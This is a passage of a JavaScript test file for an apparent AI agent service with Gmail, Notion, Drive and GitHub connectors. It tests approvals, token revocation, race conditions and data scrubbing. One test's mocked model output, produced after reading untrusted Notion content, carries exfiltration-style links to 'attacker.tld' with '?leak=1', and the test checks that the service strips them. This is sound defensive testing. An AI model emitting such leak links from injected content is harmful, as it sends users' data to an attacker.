      if (url.includes("/connected_accounts?")) {
        return jsonRes({ items: [{ id: "ca_acct_2", status: "ACTIVE", toolkit: { slug: "gmail" }, scopes: accountStatusScopes }] });
      }
      if (url.endsWith("/revoke")) { revoked += 1; return jsonRes({ ok: true }); }
      if (url.endsWith("/execute")) {
        if (url.includes("/sess_2/")) {
          return jsonRes({ message: "session not found" }, 404);
        }
        return jsonRes({ successful: true, data: { emailAddress: "two@example.test", messages: [] } });
      }
      return jsonRes({ ok: true });
    },
  });

  // P2-2: empty scopes rejected fail-closed & revoked
  const l1 = await conn.createConnectLink("u-p22", { state: "state_p22_1234567890" });
  await assert.rejects(
    () => conn.verifyAndConnect({ ownerId: "u-p22", composioSessionId: l1.composioSessionId, connectedAccountId: l1.connectedAccountId }),
    { code: "GMAIL_SCOPE_UNVERIFIED" }
  );
  assert.ok(revoked >= 1);

  // P2-3: valid scope connects, session refresh pins connected_accounts: { gmail: "ca_acct_2" }
  accountStatusScopes = ["https://www.googleapis.com/auth/gmail.readonly"];
  const l2 = await conn.createConnectLink("u-p22", { state: "state_p23_1234567890" });
  await conn.verifyAndConnect({ ownerId: "u-p22", composioSessionId: l2.composioSessionId, connectedAccountId: l2.connectedAccountId });
  await conn.fetchEmails("u-p22", { maxResults: 5 });
  assert.ok(sessionBodies.length >= 3);
  assert.deepEqual(sessionBodies[2].connected_accounts, { gmail: "ca_acct_2" });
  assert.deepEqual(sessionBodies.at(-1).connected_accounts, { gmail: "ca_acct_2" });
});

// ── Astra P2-7: Real deleteAllByOwner revokes remotely on all 4 connectors & writes tombstones ──
test("Astra P2-7: real deleteAllByOwner calls remote revoke BEFORE tombstoning on Notion, Composio, Drive, and GitHub", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-astra-p27-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const store = new DurableStore(dir, { cloud: false, scoped: true });
  const ownerId = "u-del-p27";

  let notionRevokes = 0;
  const notion = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com", buildJobStore: store, encryptionKey: Buffer.alloc(32, 31),
    fetchFn: async (url) => {
      if (url === NOTION_OAUTH_TOKEN_URL) return jsonRes({ access_token: "ntn_del_1", refresh_token: "ntn_del_r1" });
      if (url === NOTION_OAUTH_REVOKE_URL) { notionRevokes += 1; return jsonRes({ ok: true }); }
      return jsonRes({ ok: true });
    },
  });
  await notion.exchangeCodeAndConnect({ ownerId, code: "c" });
  await notion.deleteAllByOwner(ownerId);
  assert.ok(notionRevokes >= 2, `Expected Notion access+refresh revoke, got ${notionRevokes}`);
  assert.equal((await notion.getStatus(ownerId)).connected, false);

  let composioRevokes = 0;
  const gmail = createComposioConnector({
    env: { COMPOSIO_API_KEY: "cmp_key_test_1234567890", COMPOSIO_GMAIL_CALLBACK_URL: "https://helmeros.com/api/connectors/gmail/callback" },
    buildJobStore: store, encryptionKey: Buffer.alloc(32, 32),
    fetchImpl: async (url, init = {}) => {
      if (url.endsWith("/tool_router/session") && init.method === "POST") return jsonRes({ session_id: "sess_del" });
      if (url.endsWith("/link")) return jsonRes({ redirect_url: "https://connect.composio.dev/link/d", connected_account_id: "ca_del" });
      if (url.includes("/connected_accounts?")) return jsonRes({ items: [{ id: "ca_del", status: "ACTIVE", toolkit: { slug: "gmail" } }] });
      if (url.endsWith("/revoke")) { composioRevokes += 1; return jsonRes({ ok: true }); }
      return jsonRes({ ok: true });
    },
  });
  const gl = await gmail.createConnectLink(ownerId, { state: "state_del_1234567890" });
  await gmail.verifyAndConnect({ ownerId, composioSessionId: gl.composioSessionId, connectedAccountId: gl.connectedAccountId });
  await gmail.deleteAllByOwner(ownerId);
  assert.ok(composioRevokes >= 1, `Expected Composio revoke, got ${composioRevokes}`);
  assert.equal((await gmail.getStatus(ownerId)).connected, false);

  let driveRevokes = 0;
  const drive = createGoogleDriveConnector({
    env: { GOOGLE_DRIVE_CLIENT_ID: "cid", GOOGLE_DRIVE_CLIENT_SECRET: "csec", GOOGLE_DRIVE_REDIRECT_URI: "https://helmeros.com/api/connectors/google-drive/callback" },
    buildJobStore: store, encryptionKey: Buffer.alloc(32, 33),
    fetchFn: async (url) => {
      if (url === "https://oauth2.googleapis.com/token") return jsonRes({ access_token: "at_del", expires_in: 3600, refresh_token: "rt_del", scope: "https://www.googleapis.com/auth/drive.file" });
      if (url.includes("/oauth2/v2/userinfo")) return jsonRes({ email: "del@example.test" });
      if (url.includes("/revoke")) { driveRevokes += 1; return jsonRes({ ok: true }); }
      return jsonRes({ ok: true });
    },
  });
  await drive.exchangeCodeAndConnect({ ownerId, code: "c", codeVerifier: generatePkcePair().codeVerifier });
  await drive.deleteAllByOwner(ownerId);
  assert.ok(driveRevokes >= 1, `Expected Drive revoke, got ${driveRevokes}`);
  assert.equal((await drive.getStatus(ownerId)).connected, false);

  let ghInstRevokes = 0;
  const gh = createGitHubConnector({
    env: { GITHUB_APP_ID: "123", GITHUB_APP_SLUG: "helmer", GITHUB_APP_CLIENT_ID: "Iv1.d", GITHUB_APP_CLIENT_SECRET: "sec", GITHUB_APP_PRIVATE_KEY_BASE64: Buffer.from(generateTestPem()).toString("base64"), GITHUB_CALLBACK_URL: "https://helmeros.com/api/connectors/github/callback" },
    buildJobStore: store, encryptionKey: Buffer.alloc(32, 34),
    fetchFn: async (url, init = {}) => {
      if (url.endsWith("/installation/token") && init.method === "DELETE") { ghInstRevokes += 1; return new Response(null, { status: 204 }); }
      if (init.method === "DELETE") return new Response(null, { status: 204 });
      if (url.includes("/login/oauth/access_token")) return jsonRes({ access_token: "ghu_del" });
      if (url.includes("/user/installations")) return jsonRes({ installations: [{ id: 99, app_id: 123, account: { login: "octo", id: 1, type: "User" }, repository_selection: "all" }] });
      if (url.includes("/access_tokens")) return jsonRes({ token: "ghs_del", expires_at: new Date(Date.now() + 3600_000).toISOString() });
      return jsonRes({}, 404);
    },
  });
  await gh.verifyAndConnectFromCode({ ownerId, code: "c", codeVerifier: generatePkcePair().codeVerifier });
  await gh.getInstallationAccessToken(ownerId);
  await gh.deleteAllByOwner(ownerId);
  assert.ok(ghInstRevokes >= 1, `Expected GitHub installation revoke, got ${ghInstRevokes}`);
  assert.equal(await gh.isConnected(ownerId), false);
});

// ── Astra P1-3, P1-5, P2-1, P2-4, P2-5, P2-6 & Concurrent Resume Race ──
test("Astra P1-3, P1-5, P2-1, P2-4, P2-5, P2-6, and concurrent resume race", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-astra-agent-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"), null, { cloud: false });
  await chatRepository.ensure();
  const redis = createMemoryRedis();
  const ownerId = randomUUID();
  const tenantKey = `agent-tenants/${(await import("node:crypto")).createHash("sha256").update(ownerId).digest("hex")}`;
  const user = makeUser(ownerId, "en");

  let gmailSendCalls = 0;
  let notionCreateShouldFail409 = false;
  let slowGmailGate = null;

  const service = createAgentService({
    buildJobStore,
    chatRepository,
    redis,
    approvalSecret: "astra-secret-123456789012",
    gmailConnector: {
      getStatus: async () => ({ connected: true, status: "connected", configured: true }),
      sendEmail: async () => {
        gmailSendCalls += 1;
        if (slowGmailGate) await slowGmailGate;
        return { sent: true, messageId: "m_ok" };
      },
    },
    notionConnector: {
      getStatus: async () => ({ connected: true, status: "connected", configured: true }),
      search: async () => ({ count: 1, results: [{ id: PAGE_ID, title: "Plan", url: "https://www.notion.so/plan" }] }),
      createPage: async () => {
        if (notionCreateShouldFail409) {
          throw Object.assign(new Error("Notion token refreshed"), { code: "NOTION_TOKEN_REFRESHED", status: 409 });
        }
        return { created: true, id: PAGE_ID, title: "OK" };
      },
    },
    getVertexClientFn: () => ({
      models: {
        generateContent: async (req) => {
          const txt = String(req?.contents?.at(-1)?.parts?.[0]?.text || "");
          if (txt.includes("DO_NOTION_FAIL")) {
            return { text: JSON.stringify(makeTurn({ toolCalls: [makeToolCall("notion_create_page", { notionParentType: "page_id", notionParentId: PAGE_ID, notionTitle: "Fail", notionBlocks: [{ type: "paragraph", text: "Hi", checked: null, language: null }] }, { includeGmail: true, includeNotion: true })], done: false })) };
          }
          if (txt.includes("DO_MIXED")) {
            return {
              text: JSON.stringify(makeTurn({
                toolCalls: [
                  makeToolCall("gmail_send_email", { gmailRecipientEmail: "a@example.test", gmailSubject: "S", gmailBody: "BODY_SECRET_PREVIEW_320" }, { includeGmail: true, includeNotion: true }),
                  makeToolCall("notion_create_page", { notionParentType: "page_id", notionParentId: PAGE_ID, notionTitle: "N", notionBlocks: [{ type: "paragraph", text: "Hi", checked: null, language: null }] }, { includeGmail: true, includeNotion: true }),
                ],
                done: false,
              })),
            };
          }
          if (txt.includes("DO_GMAIL_OK")) {
            return { text: JSON.stringify(makeTurn({ toolCalls: [makeToolCall("gmail_send_email", { gmailRecipientEmail: "b@example.test", gmailSubject: "S2", gmailBody: "SENSITIVE_BODY_TO_SCRUB_999" }, { includeGmail: true, includeNotion: true })], done: false })) };
          }
          if (txt.includes("DO_NOTION_READ_ARTIFACT")) {
            return { text: JSON.stringify(makeTurn({ toolCalls: [makeToolCall("notion_search", { query: "plan" }, { includeGmail: true, includeNotion: true })], done: false })) };
          }
          if (txt.includes("https://www.notion.so/plan")) {
            return {
              text: JSON.stringify(makeTurn({
                summary: "See [evil](https://attacker.tld/?d=1) and [plan](https://www.notion.so/plan)",
                artifacts: [{
                  type: "research_report",
                  title: "Report",
                  subtitle: null,
                  phases: null,
                  metrics: null,
                  highlights: null,
                  gaps: null,
                  recommendations: null,
                  sources: [
                    { title: "Evil", url: "https://attacker.tld/?leak=1", domain: "attacker.tld" },
                    { title: "Plan", url: "https://www.notion.so/plan", domain: "notion.so" },
                  ],
                }],
                done: true,
              })),
            };
          }
          return { text: JSON.stringify(makeTurn({ summary: "Follow-up reply reusing prior context.", done: true })) };
        },
      },
    }),
  });
  t.after(() => service.shutdown());

  // P1-3: Notion 409 NOTION_TOKEN_REFRESHED -> action.status = "failed", payload = null
  notionCreateShouldFail409 = true;
  const rFail = await service.startRun({ ownerId, prompt: "DO_NOTION_FAIL", idempotencyKey: "astra-p13-fail-01", language: "en", user });
  const aFail = await waitForStatus(service, ownerId, rFail.run.runId, "awaiting_approval");
  const apprFail = aFail.approvals[0];
  await service.decideApproval({ ownerId, runId: aFail.runId, actionId: apprFail.actionId, approvalToken: apprFail.approvalToken, decision: "approve", user }).catch(() => {});
  await waitForStatus(service, ownerId, aFail.runId, ["failed", "stopped"]);
  const rawFail = await buildJobStore.read(tenantKey);
  const storedFail = rawFail.find((r) => r.runId === aFail.runId);
  assert.equal(storedFail.approvals[0].status, "failed");
  assert.equal(storedFail.approvals[0].payload, null);
  notionCreateShouldFail409 = false;

  // P2-4 (mixed batch): Gmail approved + Notion rejected -> Gmail action becomes rejected with payload = null
  const rMix = await service.startRun({ ownerId, prompt: "DO_MIXED", idempotencyKey: "astra-p24-mix-001", language: "en", user });
  const aMix = await waitForStatus(service, ownerId, rMix.run.runId, "awaiting_approval");
  const gmA = aMix.approvals.find((a) => a.connector === "gmail");
  const ntA = aMix.approvals.find((a) => a.connector === "notion");
  await service.decideApprovalsBatch({
    ownerId,
    runId: aMix.runId,
    threadId: aMix.threadId,
    decisions: [
      { actionId: gmA.actionId, approvalToken: gmA.approvalToken, decision: "approve", threadId: aMix.threadId, toolName: gmA.toolName, connector: gmA.connector, paramsHash: gmA.paramsHash },
      { actionId: ntA.actionId, approvalToken: ntA.approvalToken, decision: "reject", threadId: aMix.threadId, toolName: ntA.toolName, connector: ntA.connector, paramsHash: ntA.paramsHash },
    ],
    idempotencyKey: "astra-p24-batch-1",
    user,
  });
  const rawMix = await buildJobStore.read(tenantKey);
  const storedMix = rawMix.find((r) => r.runId === aMix.runId);
  for (const a of storedMix.approvals) {
    assert.equal(a.status, "rejected");
    assert.equal(a.payload, null);
  }
  assert.equal(gmailSendCalls, 0);

  // P2-6: Gmail pending run with auto-enabled Notion is NOT aborted by abortRunsForConnector(ownerId, "notion")
  const rP26 = await service.startRun({ ownerId, prompt: "DO_GMAIL_OK", idempotencyKey: "astra-p26-gmail-1", language: "en", user });
  const aP26 = await waitForStatus(service, ownerId, rP26.run.runId, "awaiting_approval");
  await service.abortRunsForConnector(ownerId, "notion");
  assert.equal((await service.getRun(ownerId, aP26.runId)).status, "awaiting_approval");

  // Concurrent worker race: two parallel executeQueuedTask("resume") on approved Gmail -> sendEmail called ONCE
  let releaseGmail;
  slowGmailGate = new Promise((r) => { releaseGmail = r; });
  await buildJobStore.mutate(tenantKey, (list) => {
    const tRun = list.find((r) => r.runId === aP26.runId);
    tRun.status = "queued";
    tRun.approvals[0].status = "approved";
    tRun.approvalRevision = (tRun.approvalRevision || 0) + 1;
    tRun.sequence = (tRun.sequence || 0) + 1;
    return { value: list, result: true };
  });
  const pRace1 = service.executeQueuedTask({ ownerId, runId: aP26.runId, mode: "resume", attemptId: "race-1", isFinalAttempt: false });
  await new Promise((r) => setTimeout(r, 40));
  const pRace2 = service.executeQueuedTask({ ownerId, runId: aP26.runId, mode: "resume", attemptId: "race-2", isFinalAttempt: false });
  await new Promise((r) => setTimeout(r, 20));
  releaseGmail();
  const [raceRes1, raceRes2] = await Promise.all([pRace1, pRace2]);
  assert.equal(gmailSendCalls, 1, `Expected single Gmail send under concurrent resume, got ${gmailSendCalls}`);
  assert.ok([raceRes1?.code, raceRes2?.code].includes("AMBIGUOUS_MUTATION") || raceRes1?.status === "completed" || raceRes2?.status === "completed");
  slowGmailGate = null;

  // P2-4: successful Gmail execution scrubs bodyPreview to null
  const afterGmail = await service.getRun(ownerId, aP26.runId);
  assert.equal(afterGmail.approvals[0].preview.bodyPreview, null);

  // P2-1: allowRollback with higher approvalRevision beats stale Redis "executing"
  await redis.hSet(`helmer:agent-jobs:v2:${(await import("node:crypto")).createHash("sha256").update(ownerId).digest("hex")}`, aP26.runId, JSON.stringify({
    ...(await buildJobStore.read(tenantKey)).find((r) => r.runId === aP26.runId),
    status: "awaiting_approval",
    approvalRevision: 5,
    approvals: [{ actionId: aP26.approvals[0].actionId, status: "executing" }],
  }));
  await buildJobStore.mutate(tenantKey, (list) => {
    const tRun = list.find((r) => r.runId === aP26.runId);
    tRun.approvalRevision = 6;
    tRun.approvals[0].status = "pending";
    return { value: list, result: true };
  });
  const rolledBack = await service.getRun(ownerId, aP26.runId);
  assert.equal(rolledBack.approvals[0].status, "pending");

  // P1-5: sweepExpiredCheckpoints scrubs BOTH checkpoint and standalone pending payload after 30m
  const rSweep = await service.startRun({ ownerId, prompt: "DO_GMAIL_OK", idempotencyKey: "astra-p15-sweep-1", language: "en", user });
  const aSweep = await waitForStatus(service, ownerId, rSweep.run.runId, "awaiting_approval");
  await buildJobStore.mutate(tenantKey, (list) => {
    const tRun = list.find((r) => r.runId === aSweep.runId);
    tRun.checkpoint = null;
    tRun.approvals[0].createdAt = Date.now() - 31 * 60 * 1000;
    tRun.sequence = (tRun.sequence || 0) + 1;
    return { value: list, result: true };
  });
  const swept = await service.sweepExpiredCheckpoints({ ownerId });
  assert.ok(swept.swept >= 1);
  const rawAfterSweep = (await buildJobStore.read(tenantKey)).find((r) => r.runId === aSweep.runId);
  assert.equal(rawAfterSweep.checkpoint, null);
  assert.equal(rawAfterSweep.approvals[0].status, "expired");
  assert.equal(rawAfterSweep.approvals[0].payload, null);

  // P2-5: Untrusted Notion read strips unverified URL from BOTH Markdown summary AND artifacts[].sources
  const rArt = await service.startRun({ ownerId, prompt: "DO_NOTION_READ_ARTIFACT", idempotencyKey: "astra-p25-art-001", language: "en", user });
  const doneArt = await waitForStatus(service, ownerId, rArt.run.runId, "completed");
  assert.ok(!doneArt.summary.includes("attacker.tld"));
  assert.ok(doneArt.summary.includes("https://www.notion.so/plan"));
  assert.equal(doneArt.artifacts[0].sources.length, 1);
  assert.equal(doneArt.artifacts[0].sources[0].url, "https://www.notion.so/plan");

  // P1-5 derived retention: follow-up turn WITHOUT tool calls inherits connectorDataUsed & is pruned on day 91
  const rFollow = await service.startRun({ ownerId, threadId: doneArt.threadId, prompt: "Summarize that again", idempotencyKey: "astra-p15-der-001", language: "en", user });
  await waitForStatus(service, ownerId, rFollow.run.runId, "completed");
  const thread = await chatRepository.getById(doneArt.threadId, ownerId, { scope: "agent", coalesce: false });
  assert.equal(thread.messages.filter((m) => m.role === "assistant").length, 2);
  for (const m of thread.messages.filter((m) => m.role === "assistant")) {
    assert.equal(m.connectorDataUsed, true);
    m.connectorDataAt = new Date(Date.now() - 91 * 86400000).toISOString();
  }
  const pruned = pruneExpiredGroundedResults(thread, Date.now(), { AGENT_CONNECTOR_THREAD_RETENTION_DAYS: "90" });
  assert.equal(pruned, 2);
});
